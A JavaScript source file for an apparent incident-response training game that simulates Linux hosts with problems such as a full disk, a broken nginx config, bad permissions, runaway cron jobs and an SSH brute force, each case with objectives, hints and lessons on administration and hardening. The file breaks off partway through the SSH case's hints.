// Ops Knight cases: real incidents on simulated hosts. Each case builds a machine, lists objectives that are
// checked against the machine's live state after every command, and explains what happened once solved.
(() => {
const { Machine, K, M, G, b64e } = window.OpsTerm;

// Seeded randomness so every reset produces the same logs.
const rng = seed => () => { seed |= 0; seed = seed + 0x6D2B79F5 | 0; let t = Math.imul(seed ^ seed >>> 15, 1 | seed); t = t + Math.imul(t ^ t >>> 7, 61 | t) ^ t; return ((t ^ t >>> 14) >>> 0) / 4294967296; };
const pick = (r, a) => a[Math.floor(r() * a.length)];
const two = n => String(n).padStart(2, '0');

// ── nginx config checker, shared by the web cases ───────────────────────────
const NGX_ARGS = { listen: [1, 9], server_name: [1, 99], root: [1, 1], index: [1, 99], try_files: [2, 99], proxy_pass: [1, 1], proxy_set_header: [2, 2], include: [1, 1], return: [1, 2], deny: [1, 1], allow: [1, 1], location: [1, 2], server: [0, 0], http: [0, 0], events: [0, 0], worker_processes: [1, 1], user: [1, 2], pid: [1, 1], error_log: [1, 2], access_log: [1, 9], sendfile: [1, 1], keepalive_timeout: [1, 2], worker_connections: [1, 1], add_header: [2, 3], client_max_body_size: [1, 1], gzip: [1, 1], autoindex: [1, 1], default_type: [1, 1], expires: [1, 2], log_not_found: [1, 1], internal: [0, 0], alias: [1, 1], fastcgi_pass: [1, 1], fastcgi_param: [2, 2], fastcgi_index: [1, 1], proxy_http_version: [1, 1], server_tokens: [1, 1], ssl_certificate: [1, 1], ssl_certificate_key: [1, 1] };
function nginxErrors(m) {
  const files = ['/etc/nginx/nginx.conf', ...m.children('/etc/nginx/sites-enabled')];
  for (const f of files) {
    const text = m.read(f); if (text == null) continue;
    let toks = [], depth = 0, line = 1, cur = '', q = null;
    const err = msg => `nginx: [emerg] ${msg} in ${f}:${line}`;
    const flushWord = () => { if (cur) { toks.push(cur); cur = ''; } };
    const check = block => {
      const [name, ...args] = toks; const lim = NGX_ARGS[name];
      if (!lim) return err(`unknown directive "${name}"`);
      if (args.length < lim[0] || args.length > lim[1]) return err(`invalid number of arguments in "${name}" directive`);
      if (block !== ['location', 'server', 'http', 'events', 'types', 'upstream'].includes(name)) return err(block ? `"${name}" directive is not allowed here` : `directive "${name}" has no opening "{"`);
      return null;
    };
    for (let i = 0; i < text.length; i++) {
      const ch = text[i];
      if (ch === '\n') line++;
      if (q) { if (ch === q) q = null; else cur += ch; continue; }
      if (ch === '"' || ch === "'") { q = ch; continue; }
      if (ch === '#') { flushWord(); while (i < text.length && text[i] !== '\n') i++; line++; continue; }
      if (/\s/.test(ch)) { flushWord(); continue; }
      if (ch === ';') { flushWord(); if (!toks.length) return err('unexpected ";"'); const e = check(false); if (e) return e; toks = []; continue; }
      if (ch === '{') { flushWord(); if (!toks.length) return err('unexpected "{"'); const e = check(true); if (e) return e; toks = []; depth++; continue; }
      if (ch === '}') { flushWord(); if (toks.length) return err('unexpected "}"'); depth--; if (depth < 0) return err('unexpected "}"'); continue; }
      cur += ch;
    }
    flushWord();
    if (toks.length) return err('unexpected end of file, expecting ";" or "}"');
    if (depth > 0) return err('unexpected end of file, expecting "}"');
  }
  return null;
}
const NGINX_MAIN = `user www-data;
worker_processes auto;
pid /run/nginx.pid;

events {
    worker_connections 768;
}

http {
    sendfile on;
    keepalive_timeout 65;
    server_tokens off;
    access_log /var/log/nginx/access.log;
    error_log /var/log/nginx/error.log;
    include /etc/nginx/sites-enabled/*;
}
`;
function addNginx(m, site, extra = {}) {
  m.write('/etc/nginx/nginx.conf', NGINX_MAIN);
  m.write('/etc/nginx/sites-enabled/' + site.name, site.conf);
  m.nginxCheck = nginxErrors;
  m.flags.nginxLive = site.conf;
  const s = m.service('nginx', {
    desc: 'A high performance web server and a reverse proxy server', cmd: 'nginx: master process /usr/sbin/nginx -g daemon on;', procName: 'nginx',
    listen: [{ proto: 'tcp', addr: '0.0.0.0', port: 80 }],
    check: mm => {
      const e = nginxErrors(mm); if (e) return [e, 'nginx: configuration file /etc/nginx/nginx.conf test failed'];
      const taken = mm.listeners().find(l => l.port === 80 && l.svc !== 'nginx');
      if (taken) return [`nginx: [emerg] bind() to 0.0.0.0:80 failed (98: Address already in use)`, 'nginx: [emerg] still could not bind()'];
      return null;
    },
    onStart: mm => { mm.flags.nginxLive = mm.read('/etc/nginx/sites-enabled/' + site.name); },
    reload: mm => { const e = nginxErrors(mm); if (e) return [e]; mm.flags.nginxLive = mm.read('/etc/nginx/sites-enabled/' + site.name); return null; },
    ...extra,
  });
  m.spawn({ user: 'www-data', cmd: 'nginx: worker process', svc: null, mem: 0.3 });
  return s;
}

// ── Log generators ──────────────────────────────────────────────────────────
const UAS = ['Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36', 'Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148 Safari/604.1', 'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 Version/18.1 Safari/605.1.15', 'Mozilla/5.0 (X11; Linux x86_64; rv:132.0) Gecko/20100101 Firefox/132.0'];
const PAGES = ['/', '/products', '/products?id=12', '/products?id=31', '/products?id=7', '/cart', '/about', '/static/app.css', '/static/app.js', '/img/logo.svg', '/search?q=lamp', '/search?q=desk+chair', '/checkout'];
const accessLine = (ip, min, sec, req, status, size, ua) => `${ip} - - [30/Nov/2026:02:${two(min)}:${two(sec)} +0000] "${req}" ${status} ${size} "-" "${ua}"`;
function normalTraffic(r, n, startMin = 0) {
  const out = [];
  for (let i = 0; i < n; i++) {
    const ip = `203.0.113.${10 + Math.floor(r() * 80)}`, p = pick(r, PAGES);
    out.push({ t: startMin * 60 + i * 7 + Math.floor(r() * 5), line: (min, sec) => accessLine(ip, min, sec, `GET ${p} HTTP/1.1`, r() < 0.04 ? 404 : 200, 512 + Math.floor(r() * 9000), pick(r, UAS)) });
  }
  return out;
}
const render = rows => rows.sort((a, b) => a.t - b.t).map(x => x.line(Math.floor(x.t / 60) % 60, x.t % 60)).join('\n') + '\n';

const sshFail = (r, ip, user, min, sec, invalid) => `Nov 30 02:${two(min)}:${two(sec)} ${'web-01'} sshd[${4000 + Math.floor(r() * 5000)}]: Failed password for ${invalid ? 'invalid user ' : ''}${user} from ${ip} port ${30000 + Math.floor(r() * 30000)} ssh2`;

// ── Cases ───────────────────────────────────────────────────────────────────
const CASES = [
// ═══════════════════════════════════════ SYSADMIN
{
  id: 'disk-full', track: 'sys', no: 'INC-2041', sev: 'P1', level: 'Beginner', minutes: 15,
  title: 'Disk full on web-01', host: 'web-01', from: 'Monitoring · disk-usage alert',
  summary: 'The shop returns 500 errors and / is at 100%.',
  ticket: ['PagerDuty woke you at 03:12: <b>/ on web-01 is at 100%</b>. Customers are getting errors at checkout.', 'Free up space without taking the shop down, and make sure it does not fill up again tonight.'],
  setup(m) {
    m.users.app = { uid: 1001, groups: ['app', 'adm'], home: '/srv/app', shell: '/usr/sbin/nologin' };
    const r = rng(41);
    m.mkdir('/srv/app', { owner: 'app', group: 'app' });
    m.write('/srv/app/server.js', '// shop API\n', { owner: 'app', group: 'app', size: 48 * K });
    m.write('/srv/app/.env', 'NODE_ENV=production\nPORT=3000\nLOG_LEVEL=debug\nDATABASE_URL=postgres://app@db-01:5432/shop\n', { owner: 'app', group: 'app', mode: 0o640 });
    m.mkdir('/srv/app/node_modules'); m.write('/srv/app/node_modules/.package-lock.json', '{}', { size: 410 * M });
    m.mkdir('/var/log/app', { owner: 'app', group: 'adm', mode: 0o750 });
    const dbg = []; for (let i = 0; i < 40; i++) { const s = 40 + i; const k = pick(r, ['cache', 'db', 'http', 'session']); dbg.push(`2026-11-30T03:12:${two(s % 60)}.${String(Math.floor(r() * 999)).padStart(3, '0')}Z DEBUG [${k}] ${k === 'cache' ? `miss key=product:${Math.floor(r() * 9000)} ttl=0` : k === 'db' ? `SELECT * FROM products WHERE id=$1 params=[${Math.floor(r() * 9000)}] ${(r() * 9).toFixed(1)}ms` : k === 'http' ? `GET /api/products/${Math.floor(r() * 9000)} 200 ${(r() * 20).toFixed(1)}ms` : `touch sid=${Math.floor(r() * 1e9).toString(16)}`}`); }
    m.write('/var/log/app/debug.log', dbg.join('\n') + '\n', { owner: 'app', group: 'adm', mode: 0o640, size: 24.6 * G });
    m.write('/var/log/app/app.log', '2026-11-30T03:11:58Z INFO listening on 127.0.0.1:3000\n2026-11-30T03:12:01Z ERROR Error: ENOSPC: no space left on device, write\n2026-11-30T03:12:01Z ERROR failed to persist session: ENOSPC\n', { owner: 'app', group: 'adm', mode: 0o640, size: 48 * M });
    m.mkdir('/var/log/nginx', { owner: 'root', group: 'adm' });
    m.write('/var/log/nginx/access.log', render(normalTraffic(r, 30)), { group: 'adm', mode: 0o640, size: 310 * M });
    m.write('/var/log/nginx/error.log', '2026/11/30 03:11:02 [crit] 812#812: *48211 pwrite() "/var/lib/nginx/body/0000012" failed (28: No space left on device)\n2026/11/30 03:11:40 [error] 812#812: *48230 upstream prematurely closed connection while reading response header from upstream, upstream: "http://127.0.0.1:3000/checkout"\n', { group: 'adm', mode: 0o640, size: 2 * M });
    m.mkdir('/var/backups/db');
    for (let d = 24; d <= 30; d++) m.write(`/var/backups/db/shop-2026-11-${d}.sql.gz`, '', { size: 1.1 * G });
    m.write('/etc/logrotate.d/app', '/var/log/app/*.log {\n    daily\n    rotate 7\n    compress\n    missingok\n    copytruncate\n}\n');
    addNginx(m, { name: 'shop.conf', conf: 'server {\n    listen 80;\n    server_name shop.example.com;\n    location / {\n        proxy_pass http://127.0.0.1:3000;\n    }\n}\n' });
    const app = m.service('app', {
      desc: 'Shop API (Node.js)', user: 'app', cmd: 'node /srv/app/server.js', procName: 'node', cpu: 7.5, mem: 6.1,
      listen: [{ proto: 'tcp', addr: '127.0.0.1', port: 3000 }],
      check: mm => mm.used() >= mm.disk.total ? ['Error: ENOSPC: no space left on device, open \'/var/log/app/app.log\'', 'node: exiting with code 1'] : null,
      onStart: mm => {
        const lvl = /LOG_LEVEL=(\w+)/.exec(mm.read('/srv/app/.env') || '')?.[1] || 'info';
        mm.flags.logLevel = lvl;
        const pid = mm.services.app.pid;
        for (const f of ['/var/log/app/app.log', '/var/log/app/debug.log']) { if (!mm.node(f) && (f.includes('app.log') || lvl === 'debug')) mm.write(f, '', { owner: 'app', group: 'adm', mode: 0o640, size: 0 }); if (mm.node(f)) mm.node(f).open = pid; }
      },
    });
    m.flags.logLevel = 'debug';
    m.node('/var/log/app/debug.log').open = app.pid; m.node('/var/log/app/app.log').open = app.pid;
    m.disk.base = 40 * G - (m.used() - m.disk.base);
    m.onTick = mm => {
      const a = mm.services.app;
      if (a.active === 'active' && mm.flags.logLevel === 'debug') { const n = mm.node('/var/log/app/debug.log'); const grow = Math.min(80 * M, mm.disk.total - mm.used()); if (n && n.open === a.pid) n.size = (n.size ?? 0) + grow; else { const d = mm.deleted.find(x => x.pid === a.pid && x.path.endsWith('debug.log')); if (d) d.size += grow; } }
    };
    m.http = req => {
      if (m.used() >= m.disk.total * 0.995) return { status: 500, body: '<h1>500 Internal Server Error</h1>\n' };
      if (req.svc === 'nginx' && m.services.app.active !== 'active') return { status: 502, body: '<h1>502 Bad Gateway</h1>\n' };
      return { status: 200, body: '<!doctype html><title>Shop</title><h1>Shop is open</h1>\n' };
    };
  },
  objectives: [
    { text: 'Get / below 80% used', check: m => m.used() / m.disk.total < 0.8 },
    { text: 'Keep the shop running: app and nginx both active', check: m => m.services.app.active === 'active' && m.services.nginx.active === 'active' },
    { text: 'Stop the root cause: the app must be running without debug logging', check: m => m.services.app.active === 'active' && m.flags.logLevel !== 'debug' },
  ],
  hints: [
    'Confirm which filesystem is full with <code>df -h</code>, then find the big directory: <code>sudo du -sh /var/*</code>. Keep drilling down.',
    '<code>/var/log/app/debug.log</code> is enormous. Deleting a file that a process still has open does not free its space. Empty it in place instead: <code>sudo truncate -s 0 /var/log/app/debug.log</code>.',
    'Already deleted it? <code>sudo lsof +L1</code> lists deleted files that are still held open. Restarting that service lets go of them.',
    'Why was it debug-logging at all? Look in <code>/srv/app/.env</code>. Change <code>LOG_LEVEL=debug</code> to <code>info</code> with <code>sudo nano /srv/app/.env</code>, then <code>sudo systemctl restart app</code>.',
  ],
  learned: [
    '<b>df vs du.</b> <code>df</code> reports what the filesystem thinks is used; <code>du</code> adds up the files it can see. When they disagree, a deleted file is usually still open.',
    '<b>Deleted is not freed.</b> Space comes back only when the last process closes the file. Use <code>truncate -s 0</code> on live logs, or <code>lsof +L1</code> to find the holder.',
    '<b>Fix the cause, not the symptom.</b> Someone left debug logging on in production. Log levels belong in config reviews, and logrotate with <code>copytruncate</code> keeps logs bounded.',
    '<b>Alert earlier.</b> An alert at 80% gives you hours. One at 100% gives you an outage.',
  ],
},
{
  id: 'nginx-down', track: 'sys', no: 'INC-2044', sev: 'P1', level: 'Beginner', minutes: 15,
  title: 'nginx will not start', host: 'web-02', from: 'Dev team · #shop-deploys',
  summary: 'The shop is down after a config change, and someone "tried a few things".',
  ticket: ['“Pushed a tiny change to the nginx config at 02:50 and the shop went down. Tried a few things to get it back. Sorry!” — Jamie, dev team', 'Get the shop serving again on port 80, and leave the box in a state that survives a reboot.'],
  setup(m) {
    m.hostname = 'web-02'; m.write('/etc/hostname', 'web-02\n');
    const conf = `server {
    listen 80;
    server_name shop.example.com;
    root /var/www/shop;

    location / {
        try_files $uri @app;
    }

    location @app {
        proxy_pass http://127.0.0.1:3000
        proxy_set_header Host $host;
        proxy_set_header X-Real-IP $remote_addr;
    }
}
`;
    const ng = addNginx(m, { name: 'shop.conf', conf });
    m.stopService('nginx'); ng.active = 'failed';
    ng.logs = [];
    m.log('nginx', 'Starting nginx.service - A high performance web server and a reverse proxy server...');
    m.log('nginx', 'nginx: [emerg] invalid number of arguments in "proxy_pass" directive in /etc/nginx/sites-enabled/shop.conf:12');
    m.log('nginx', 'nginx: configuration file /etc/nginx/nginx.conf test failed');
    m.log('nginx', "nginx.service: Control process exited, code=exited, status=1/FAILURE");
    m.log('nginx', "nginx.service: Failed with result 'exit-code'.");
    m.service('apache2', { desc: 'The Apache HTTP Server', cmd: '/usr/sbin/apache2 -k start', procName: 'apache2', listen: [{ proto: 'tcp', addr: '0.0.0.0', port: 80 }] });
    m.log('apache2', 'Started apache2.service - The Apache HTTP Server.');
    m.write('/var/www/html/index.html', '<h1>Apache2 Debian Default Page</h1>\n');
    m.mkdir('/var/www/shop'); m.write('/var/www/shop/robots.txt', 'User-agent: *\n');
    m.service('shop', { desc: 'Shop API', user: 'www-data', cmd: 'node /srv/shop/server.js', procName: 'node', cpu: 3.1, mem: 4.4, listen: [{ proto: 'tcp', addr: '127.0.0.1', port: 3000 }] });
    m.write('/home/admin/.bash_history', 'sudo systemctl restart nginx\nsudo apt install apache2\nsudo systemctl start apache2\n', { owner: 'admin', group: 'admin' });
    m.lastLog.unshift('jamie    pts/1        10.0.5.77        Mon Nov 30 02:51 - 03:05  (00:14)');
    m.users.jamie = { uid: 1003, groups: ['jamie', 'sudo'], home: '/home/jamie', shell: '/bin/bash' };
    m.write('/home/jamie/.bash_history', 'sudo nano /etc/nginx/sites-enabled/shop.conf\nsudo systemctl restart nginx\nsudo systemctl status nginx\nsudo apt install -y apache2\nsudo systemctl start apache2\ncurl localhost\n', { owner: 'jamie', group: 'jamie', mode: 0o600 });
    m.http = req => req.svc === 'apache2' ? { status: 200, body: '<!doctype html><title>Apache2 Debian Default Page: It works</title>\n<h1>Apache2 Debian Default Page</h1>\n' } : (m.services.shop.active === 'active' ? { status: 200, body: '<!doctype html><title>Shop</title><h1>Shop is open</h1>\n' } : { status: 502, body: '<h1>502 Bad Gateway</h1>\n' });
  },
  objectives: [
    { text: 'nginx -t reports the configuration as valid', check: m => !nginxErrors(m) },
    { text: 'nginx is running and owns port 80', check: m => m.services.nginx.active === 'active' && m.listeners().find(l => l.port === 80)?.svc === 'nginx' },
    { text: 'http://localhost/ shows the shop, not a default page', check: m => m.services.nginx.active === 'active' && m.services.shop.active === 'active' && m.listeners().find(l => l.port === 80)?.svc === 'nginx' },
    { text: 'Apache will not grab port 80 again after a reboot', check: m => !m.services.apache2.enabled },
  ],
  hints: [
    'Ask systemd why it failed: <code>systemctl status nginx</code> and <code>journalctl -u nginx</code>. The error names a file and a line number.',
    'Open it with line numbers: <code>cat -n /etc/nginx/sites-enabled/shop.conf</code>. nginx reports the line where a statement ended, so the mistake is often on the line above.',
    'The <code>proxy_pass</code> line is missing its semicolon. Fix it with <code>sudo nano /etc/nginx/sites-enabled/shop.conf</code> and check with <code>sudo nginx -t</code>.',
    'Still "Address already in use"? <code>sudo ss -tlnp</code> shows who holds port 80. Stop it, disable it with <code>sudo systemctl disable apache2</code>, then start nginx.',
  ],
  learned: [
    '<b>Read the error before trying fixes.</b> <code>journalctl -u nginx</code> pointed at the exact file and line from the start.',
    '<b>nginx -t before every restart.</b> It validates the config without touching the running server, so a typo never takes the site down.',
    '<b>“Trying a few things” leaves debris.</b> Installing Apache took port 80, which hid the real problem behind a second one. <code>ss -tlnp</code> answers “who is on this port” in one line.',
    '<b>enable vs start.</b> <code>start</code> is now; <code>enable</code> is at boot. Disable what you do not want coming back.',
  ],
},
{
  id: 'permissions', track: 'sys', no: 'INC-2050', sev: 'P2', level: 'Intermediate', minutes: 20,
  title: 'Deploys fail with Permission denied', host: 'web-01', from: 'CI pipeline · deploy job #8812',
  summary: 'The deploy user cannot write releases and uploads are failing.',
  ticket: ['The 02:50 deploy failed: <code>mkdir: cannot create directory \'/var/www/shop/releases/20261130-0250\': Permission denied</code>. Customer image uploads are failing too.', 'A previous admin “fixed” something similar with <code>chmod 777</code>. Make both work properly with least privilege: nothing world-writable, and the database config readable only by the people who need it.'],
  setup(m) {
    m.users.deploy = { uid: 1002, groups: ['deploy', 'www-data'], home: '/home/deploy', shell: '/bin/bash' };
    m.users['www-data'].groups = ['www-data'];
    m.mkdir('/home/deploy', { owner: 'deploy', group: 'deploy' });
    m.write('/home/deploy/deploy.log', '[02:50:12] building release 20261130-0250\n[02:50:40] uploading artifacts\nmkdir: cannot create directory \'/var/www/shop/releases/20261130-0250\': Permission denied\n[02:50:40] deploy FAILED\n', { owner: 'deploy', group: 'deploy' });
    m.mkdir('/var/www/shop', { owner: 'root', group: 'root', mode: 0o755 });
    m.mkdir('/var/www/shop/releases', { owner: 'root', group: 'root', mode: 0o755 });
    m.mkdir('/var/www/shop/releases/20261128-1410', { owner: 'deploy', group: 'www-data', mode: 0o755 });
    m.write('/var/www/shop/releases/20261128-1410/index.html', '<h1>Shop</h1>\n', { owner: 'deploy', group: 'www-data' });
    m.mkdir('/var/www/shop/shared', { owner: 'root', group: 'root', mode: 0o755 });
    m.mkdir('/var/www/shop/shared/uploads', { owner: 'root', group: 'root', mode: 0o755 });
    m.write('/var/www/shop/shared/uploads/IMG_2101.jpg', '', { owner: 'root', group: 'root', size: 2.1 * M });
    m.mkdir('/var/www/shop/shared/config', { owner: 'root', group: 'root', mode: 0o777 });
    m.write('/var/www/shop/shared/config/database.yml', 'production:\n  adapter: postgresql\n  host: db-01\n  username: shop\n  password: "Tr0ub4dor&3"\n', { owner: 'root', group: 'root', mode: 0o666 });
    m.mkdir('/var/log/app', { owner: 'www-data', group: 'adm', mode: 0o750 });
    m.write('/var/log/app/app.log', "2026-11-30T02:41:09Z ERROR upload failed: EACCES: permission denied, open '/var/www/shop/shared/uploads/IMG_2231.jpg'\n2026-11-30T02:44:51Z ERROR upload failed: EACCES: permission denied, open '/var/www/shop/shared/uploads/IMG_2232.png'\n", { owner: 'www-data', group: 'adm', mode: 0o640 });
    m.service('shop', { desc: 'Shop web app', user: 'www-data', cmd: 'php-fpm: pool www', procName: 'php-fpm8.2', listen: [{ proto: 'tcp', addr: '127.0.0.1', port: 9000 }] });
    addNginx(m, { name: 'shop.conf', conf: 'server {\n    listen 80;\n    root /var/www/shop/releases/20261128-1410;\n}\n' });
  },
  objectives: [
    { text: 'The deploy user can create new releases in /var/www/shop/releases', check: m => m.can('deploy', '/var/www/shop/releases', 2) && m.can('deploy', '/var/www/shop/releases', 1) },
    { text: 'The web app (www-data) can save files in shared/uploads', check: m => m.can('www-data', '/var/www/shop/shared/uploads', 2) && m.can('www-data', '/var/www/shop/shared/uploads', 1) },
    { text: 'Nothing under /var/www is world-writable', check: m => [...m.fs].every(([k, v]) => !k.startsWith('/var/www') || !(v.mode & 0o002)) },
    { text: 'database.yml is readable by the app but not by every user', check: m => { const p = '/var/www/shop/shared/config/database.yml'; return !(m.node(p).mode & 0o004) && m.can('www-data', p, 4) && m.can('www-data', '/var/www/shop/shared/config', 1); } },
  ],
  hints: [
    'See who owns what: <code>ls -la /var/www/shop /var/www/shop/shared</code>, and who deploy is: <code>id deploy</code>.',
    'Test as the user without guessing: <code>sudo -u deploy mkdir /var/www/shop/releases/test</code>.',
    'deploy is in the <code>www-data</code> group. Giving the releases directory to deploy works: <code>sudo chown deploy:www-data /var/www/shop/releases</code>.',
    'For uploads, the app runs as www-data: <code>sudo chown www-data:www-data /var/www/shop/shared/uploads</code>. Find world-writable paths with <code>find /var/www -perm -o+w</code>, then fix the config dir with <code>sudo chown -R root:www-data …/config</code> and <code>sudo chmod 750 …/config</code>, <code>sudo chmod 640 …/database.yml</code>.',
  ],
  learned: [
    '<b>Permissions are owner, group, others.</b> <code>rwxr-x---</code> (750) means the owner does anything, the group reads and enters, everyone else gets nothing.',
    '<b>Directories need x to enter.</b> A readable file in a directory without x for you is still unreachable.',
    '<b>777 is never the fix.</b> It hands every local user, and any compromised service, write access. Here it also exposed the database password to every account on the box.',
    '<b>Test as the user.</b> <code>sudo -u USER command</code> proves a fix in one line instead of waiting for the next deploy.',
  ],
},
{
  id: 'runaway', track: 'sys', no: 'INC-2057', sev: 'P2', level: 'Intermediate', minutes: 20,
  title: 'Load average 15 on reports-01', host: 'reports-01', from: 'Monitoring · load-average alert',
  summary: 'Everything is slow; the same job seems to be running over and over.',
  ticket: ['reports-01 has a load average of 15 on a 4-core box and the internal dashboard times out.', 'Find what is eating the CPU, get the box back to normal, and stop it happening again tomorrow.'],
  setup(m) {
    m.hostname = 'reports-01'; m.write('/etc/hostname', 'reports-01\n');
    m.users.reports = { uid: 1004, groups: ['reports'], home: '/opt/reports', shell: '/bin/bash' };
    m.mkdir('/opt/reports', { owner: 'reports', group: 'reports' });
    m.write('/opt/reports/export.py', '#!/usr/bin/env python3\n# Full export of the orders table to CSV. Takes ~20 minutes on the current data set.\n', { owner: 'reports', group: 'reports', mode: 0o755 });
    m.mkdir('/var/log/reports', { owner: 'reports', group: 'reports' });
    const log = []; for (let i = 0; i < 8; i++) { const mm = 20 + i * 5; log.push(`[02:${two(mm % 60)}:01] export started (pid ${3100 + i})`); if (i < 2) log.push(`[02:${two((mm + 22) % 60)}:14] exported 1,204,331 rows in 1318s`); }
    m.write('/var/log/reports/export.log', log.join('\n') + '\n', { owner: 'reports', group: 'reports' });
    m.crontabs.reports = '# m h  dom mon dow   command\n*/5 * * * * /usr/bin/python3 /opt/reports/export.py --full >> /var/log/reports/export.log 2>&1\n';
    m.service('dashboard', { desc: 'Internal reports dashboard', user: 'reports', cmd: 'gunicorn dashboard:app -b 127.0.0.1:8000', procName: 'gunicorn', cpu: 1.2, mem: 3.0, listen: [{ proto: 'tcp', addr: '127.0.0.1', port: 8000 }] });
    const starts = ['02:30', '02:35', '02:40', '02:45', '02:50', '02:55', '03:00', '03:05'];
    starts.slice(2).forEach((s, i) => m.spawn({ user: 'reports', cmd: '/usr/bin/python3 /opt/reports/export.py --full', cpu: 58 + i * 3.7, mem: 4.2, start: s, time: `${14 - i * 2}:${two(i * 7)}`, stat: 'R', tag: 'export' }));
    m.spawn({ pid: 61, cmd: '[kswapd0]', kernel: true, cpu: 0.3, mem: 0 });
    const upd = mm => { const n = mm.procs.filter(p => p.tag === 'export').length; mm.load = [0.4 + n * 2.45, 0.6 + n * 2.3, 0.8 + n * 2.1]; mm.flags.memUsed = (2 + n * 0.9).toFixed(1) + 'Gi'; };
    upd(m);
    m.onTick = mm => {
      const cron = mm.crontabs.reports || '';
      const line = cron.split('\n').find(l => l.includes('export.py') && !l.trim().startsWith('#'));
      if (line && mm.minute % 5 === 0 && !line.includes('flock') && /^\*\/(\d+)|^\*\s/.test(line.trim())) mm.spawn({ user: 'reports', cmd: '/usr/bin/python3 /opt/reports/export.py --full', cpu: 61, mem: 4.2, start: '03:' + two(14 + mm.minute % 40), time: '0:03', stat: 'R', tag: 'export' });
      upd(mm);
    };
  },
  questions: [{ text: 'Which user owns the runaway processes?', answers: ['reports'] }],
  objectives: [
    { text: 'At most one export is running', check: m => m.procs.filter(p => p.tag === 'export').length <= 1 },
    { text: 'The cron job can no longer pile up runs on top of each other', check: m => { const l = (m.crontabs.reports || '').split('\n').find(x => x.includes('export.py') && !x.trim().startsWith('#')); if (!l) return true; if (l.includes('flock')) return true; const min = l.trim().split(/\s+/)[0], hr = l.trim().split(/\s+/)[1]; return !(min === '*' || /^\*\/\d+$/.test(min) && +min.slice(2) < 30) || (hr !== '*' && !hr.startsWith('*/')); } },
    { text: 'Load average back under 4', check: m => m.load[0] < 4 },
  ],
  hints: [
    '<code>top</code> or <code>ps aux --sort=-%cpu | head</code> shows the busiest processes. How many copies of the same thing do you see?',
    'They belong to another user, so you need sudo: <code>sudo pkill -f export.py</code>.',
    'They will be back in five minutes. Check what starts them: <code>sudo crontab -u reports -l</code>. Each run takes ~22 minutes (see <code>/var/log/reports/export.log</code>) but starts every 5.',
    'Edit it with <code>sudo crontab -u reports -e</code>. Run it nightly (<code>0 2 * * *</code>), or prevent overlap with <code>flock -n /tmp/export.lock /usr/bin/python3 …</code>.',
  ],
  learned: [
    '<b>Load average is a queue length.</b> 15 on 4 cores means work was waiting for CPU nearly four times over.',
    '<b>Kill, then find the parent.</b> Killing the processes buys minutes; the cron entry would have restarted them.',
    '<b>Schedules must outlast the job.</b> A 22-minute job every 5 minutes stacks up forever. Use a sane schedule, and <code>flock -n</code> so a run never starts while the last one is still going.',
  ],
},
// ═══════════════════════════════════════ SECURITY
{
  id: 'ssh-brute', track: 'sec', no: 'SEC-0912', sev: 'P2', level: 'Beginner', minutes: 20,
  title: 'SSH brute force on web-01', host: 'web-01', from: 'SOC · auth anomaly rule',
  summary: 'Thousands of failed SSH logins overnight. Stop them without locking yourself out.',
  ticket: ['The SOC flagged <b>thousands of failed SSH logins</b> on web-01 overnight. Nobody got in (yet).', 'Find the source, block it at the host firewall, and harden SSH so passwords cannot be guessed at all. You are connected over SSH from <code>10.0.5.99</code>: do not cut off your own session.'],
  setup(m) {
    const r = rng(912), rows = [];
    const users = ['root', 'root', 'root', 'admin', 'ubuntu', 'test', 'oracle', 'postgres', 'git', 'user', 'pi'];
    for (let i = 0; i < 1460; i++) { const u = pick(r, users); rows.push({ t: Math.floor(r() * 3500), line: (mi, s) => sshFail(r, '198.51.100.77', u, mi, s, u !== 'root' && u !== 'admin') }); }
    for (let i = 0; i < 64; i++) { const u = pick(r, users); rows.push({ t: Math.floor(r() * 3500), line: (mi, s) => sshFail(r, '203.0.113.45', u, mi, s, u !== 'root' && u !== 'admin') }); }
    for (let i = 0; i < 9; i++) rows.push({ t: Math.floor(r() * 3500), line: (mi, s) => sshFail(r, '192.0.2.10', 'admin', mi, s, false) });
    rows.push({ t: 3420, line: (mi, s) => `Nov 30 02:${two(mi)}:${two(s)} web-01 sshd[9911]: Accepted publickey for admin from 10.0.5.99 port 51022 ssh2: ED25519 SHA256:q1Xb…` });
    m.write('/var/log/auth.log', render(rows), { group: 'adm', mode: 0o640 });
    m.write('/etc/ssh/sshd_config', '# /etc/ssh/sshd_config\nPort 22\n#ListenAddress 0.0.0.0\n\nPermitRootLogin yes\n#MaxAuthTries 6\n\nPubkeyAuthentication yes\nPasswordAuthentication yes\nKbdInteractiveAuthentication no\nUsePAM yes\n\nX11Forwarding yes\nSubsystem sftp /usr/lib/openssh/sftp-server\n');
    m.flags.sshLive = m.read('/etc/ssh/sshd_config');
    const ssh = m.services.ssh;
    const apply = mm => { mm.flags.sshLive = mm.read('/etc/ssh/sshd_config'); return null; };
    ssh.reload = apply; ssh.onStart = apply;
    addNginx(m, { name: 'site.conf', conf: 'server {\n    listen 80;\n    root /var/www/html;\n}\n' });
  },
  questions: [
    { text: 'Which IP address made the most failed attempts?', answers: ['198.51.100.77'] },
    { text: 'Which account name was tried most often?', answers: ['root'] },
  ],
  objectives: [
    { text: 'Firewall on, and it actually blocks 198.51.100.77 from SSH', check: m => m.ufw.enabled && !m.ufwAllows('198.51.100.77', 22) },
    { text: 'You (10.0.5.99) and the website stay reachable', check: m => m.ufw.enabled && m.ufwAllows('10.0.5.99', 22) && m.ufwAllows('192.0.2.200', 80) },
    { text: 'SSH no longer accepts passwords or root logins, and the change is live', check: m => { const live = m.flags.sshLive || ''; const v = k => { const l = live.split('\n').filter(x => new RegExp('^\\s*' + k + '\\s', 'i').test(x)); return (l[0] || '').trim().split(/\s+/)[1]?.toLowerCase(); }; return v('PasswordAuthentication') === 'no' && ['no', 'prohibit-password'].includes(v('PermitRootLogin')); } },
  ],
  hints: [
    'Count failures per IP: <code>sudo grep "Failed password" /var/log/auth.log | awk \'{print $(NF-3)}\'</code> pulls out the IP. Pipe it through <code>sort | uniq -c | sort -rn | head</code>.',
    'The words "invalid user" shift the columns from the left, so count from the right: the username is always <code>$(NF-5)</code>. Same pipeline, different field.',
